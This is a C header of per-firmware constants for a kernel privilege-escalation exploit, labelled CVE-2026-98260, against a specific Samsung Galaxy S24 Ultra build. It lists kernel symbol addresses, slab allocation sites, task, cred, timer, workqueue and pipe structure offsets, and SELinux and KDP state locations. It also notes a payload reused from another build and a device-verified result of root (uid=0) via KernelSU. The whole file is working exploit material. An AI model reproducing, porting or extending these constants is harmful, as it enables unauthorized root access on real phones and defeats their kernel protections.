/*
 * offsets.h -- per-build constants for the CVE-2026-98260 (posix-cputimers)
 * payload.
 *
 * Device  : Samsung Galaxy S24 Ultra (SM-S9280 / e3q / Snapdragon 8 Gen 3 / CHC)
 * Firmware: S9280ZCS6EZL2 (One UI 9.0 / Android 17, security rebuild)
 * Kernel  : 6.1.162-android14-11-3610365-abS9280ZCS6EZL2
 * Built   : #1 SMP PREEMPT Mon Dec 21 09:36:28 UTC 2026 (clang 17.0.2)
 * Source  : boot.img of SAMFW.COM_SM-S9280_CHC_S9280ZCS6EZL2_fac.zip
 *           (kernel 38,140,416 B, sha256 473bd68482bdb8ff1b64de2125e3596628732e7b28146951693ae94614aa6897)
 *
 * Derived from the recovery of the kernel with vmlinux-to-elf (107,608
 * symbols, base 0xffffffc008000000), capstone disassembly of the three
 * kmem_cache_alloc call sites, a BTF parse of the image and a symbol-level
 * diff against S9280ZCU6EZK5.  SAME CONSTANTS as S9280ZCU6EZK5 / EZK1:
 *   - the three kmem_cache_alloc return sites are identical
 *     (0xffffffc00819395c / 0xffffffc0080e5324 / 0xffffffc0080ac27c);
 *   - call_usermodehelper_exec_work (0xffffffc0080d3bfc) and every static
 *     data symbol are identical;
 *   - BTF struct sizes/offsets are identical;
 *   - begin_new_exec still cleans up after exec_mmap (98260 vulnerable:
 *     exec_mmap -> posix_cpu_timers_exit -> exit_itimers -> flush_itimer_signals).
 * EZL2 is a rebuild of the same 3610365 kernel (Dec 21 vs EZK5 Nov 30):
 * the image is not byte-identical (6.4 MB of 38.1 MB differ), some helper
 * functions moved (+0xF8/+0x100: memmove/memset/timerqueue_del/spinlocks...),
 * and the esp4/esp6 init line numbers changed; all callers resolve to the
 * same symbols and the payload's constants are unaffected.
 *
 * Payload/endgame: umhpipe (mrlihx EZK5 "std" build, libtimer_std_ezk5.so,
 * sha256 6759f4ac...), reused byte-for-byte from targets/S9280ZCU6EZK5.
 * Do NOT use the "fake" cred endgame on this kernel family (it panics at
 * kdp_enable_alias; see docs/port-98260-S9280ZCU6EZK5.md).
 *
 * Status: device-verified on SM-S9280 / S9280ZCS6EZL2 (2026-12-29): umhpipe +
 * KernelSU driver 3.2.5 (32525), su -c id -> uid=0 context=u:r:ksu:s0.
 */
#ifndef OFFSETS_H_E3Q_EZL2
#define OFFSETS_H_E3Q_EZL2

/* do_timer_create: bl kmem_cache_alloc @ ...193958 -> return ...19395c (+0xa8) */
#define STATIC_TIMER_SITE        0xffffffc00819395cULL
#define TIMER_SITE_LOW21         0x19395cULL
#define TIMER_ALLOC              0x108ULL   /* sizeof(k_itimer), BTF */

/* cred: kmem_cache_alloc in prepare_creds @ ...0e5320 -> ...0e5324 (+0x20) */
#define CRED_SITE_STATIC         0xffffffc0080e5324ULL
#define CRED_REQ                 0xb0ULL    /* sizeof(cred), BTF */
#define CRED_ALLOC               0xc0ULL    /* HWCACHE_ALIGN */
#define CRED_ALLOC_KDP           0xd0ULL    /* KDP-tracked cred slab */

/* task_struct: kmem_cache_alloc_node in dup_task_struct @ ...0ac278 -> ...0ac27c */
#define TASK_SITE_STATIC         0xffffffc0080ac27cULL
#define TASK_ALLOC_LOW21         0xac27cULL
#define TASK_ALLOC_BYTES         0x12c0ULL  /* sizeof(task_struct), BTF */
#define OFF_TASK_CRED            0x838ULL   /* BTF */
#define OFF_TASK_LOGINUID        0x8f8ULL   /* BTF */

/* kallsyms (link-time) -- identical to EZIF/EZJ1/EZK1 */
#define SELINUX_STATE_STATIC     0xffffffc00a542618ULL
#define PANIC_ON_WARN_STATIC     0xffffffc00a25ac08ULL
#define KDP_ENABLE_STATIC        0xffffffc0097c5f18ULL
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc00a25ac60ULL
#define UMH_EXEC_WORK_STATIC     0xffffffc0080d3bfcULL
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00922ad50ULL
#define CREDS_FAST_HASH_STATIC   0xffffffc00a5c6d08ULL
#define ROOT_USER_STATIC         0xffffffc00a280ac0ULL
#define INIT_USER_NS_STATIC      0xffffffc00a280830ULL
#define INIT_UCOUNTS_STATIC      0xffffffc00a282298ULL
#define INIT_GROUPS_STATIC       0xffffffc00a281de0ULL

/* BTF-verified structure offsets used by the payload (6.1.162, same as EZIF) */
#define OFF_KITIMER_IT_SIGNAL            0x60ULL
#define OFF_SIGNAL_POSIX_CPUTIMERS       0x120ULL
#define POSIX_CPUTIMER_BASE_STRIDE       0x18ULL
#define POSIX_CPUTIMER_BASE_TQHEAD       0x8ULL
#define POSIX_CPUTIMER_NBASES            3
#define WQ_DFL_PWQ_OFF                   0xb0ULL   /* workqueue_struct.dfl_pwq */
#define PWQ_POOL_OFF                     0x00ULL
#define PWQ_WQ_OFF                       0x08ULL
#define PWQ_WORK_COLOR_OFF               0x10ULL
#define PWQ_NR_IN_FLIGHT_OFF             0x1cULL
#define PWQ_NR_ACTIVE_OFF                0x5cULL
#define PWQ_MAX_ACTIVE_OFF               0x60ULL
#define POOL_WORKLIST_OFF                0x28ULL
#define POOL_NR_WORKERS_OFF              0x38ULL
#define POOL_NR_IDLE_OFF                 0x3cULL
#define PIPE_INFO_BUF_OFF                0xa8ULL
#define PIPE_BUF_FAKE_OFF                0x28ULL
#define STRUCT_PAGE_SIZE                 0x40ULL
#define VMEMMAP_BASE                     0xfffffffe00000000ULL
#define LINEAR_MAP_BASE                  0xffffff7f80000000ULL
#define MEMSTART_ADDR                    0x80000000ULL
#define KERNEL_VA_BASE                   0xffffffc008000000ULL
#define KERNEL_PHYS_LOAD                 0xa8000000ULL

#endif /* OFFSETS_H_E3Q_EZL2 */
